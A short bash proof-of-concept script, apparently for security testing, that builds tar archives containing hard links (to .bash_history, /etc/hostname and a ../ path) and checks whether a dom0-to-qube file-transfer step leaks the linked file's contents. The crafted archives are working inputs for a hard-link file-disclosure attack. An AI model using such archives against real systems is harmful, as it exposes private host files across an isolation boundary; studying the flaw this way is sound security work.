#!/bin/bash
# Can a hard link inside the requested folder expose a file dom0 already has?
set -u
X=$(mktemp -d)
cd "$X"
mkdir -p dest dest2
python3 - <<'PY'
import io, tarfile, time
now = int(time.time())
def member(name, kind, **kw):
    ti = tarfile.TarInfo(name); ti.type = kind; ti.mtime = now
    for k, v in kw.items(): setattr(ti, k, v)
    return ti
with tarfile.open("hl.tgz", "w:gz", format=tarfile.GNU_FORMAT) as t:
    t.addfile(member("payload", tarfile.DIRTYPE, mode=0o755))
    t.addfile(member("payload/readme.txt", tarfile.REGTYPE, size=6), io.BytesIO(b"hello\n"))
    t.addfile(member("payload/notes.txt", tarfile.LNKTYPE, linkname=".bash_history"))
with tarfile.open("hl2.tgz", "w:gz", format=tarfile.GNU_FORMAT) as t:
    t.addfile(member("payload/abs", tarfile.LNKTYPE, linkname="/etc/hostname"))
    t.addfile(member("payload/up", tarfile.LNKTYPE, linkname="../../../etc/hostname"))
PY
tar --version | head -1
echo "secret typed in dom0" > dest/.bash_history
echo "== listing"; tar tvzf hl.tgz
echo "== extract only the requested name: tar xzf hl.tgz --no-unquote -C dest -- payload"
tar xzf hl.tgz --no-unquote -C dest -- payload; echo "rc=$?"
ls -i dest/.bash_history dest/payload/notes.txt
echo "dest/payload/notes.txt: $(cat dest/payload/notes.txt)"
echo "== the File transfer tab's dom0 -> qube command archives it as a plain file:"
tar czf - -C dest payload | tar tvzf -
echo "content sent: $(tar czf - -C dest payload | tar xzOf - payload/notes.txt)"
echo "== hard links to an absolute or ../ target"
tar xzf hl2.tgz --no-unquote -C dest2 -- payload; echo "rc=$?"; ls -A dest2/payload
rm -rf "$X"
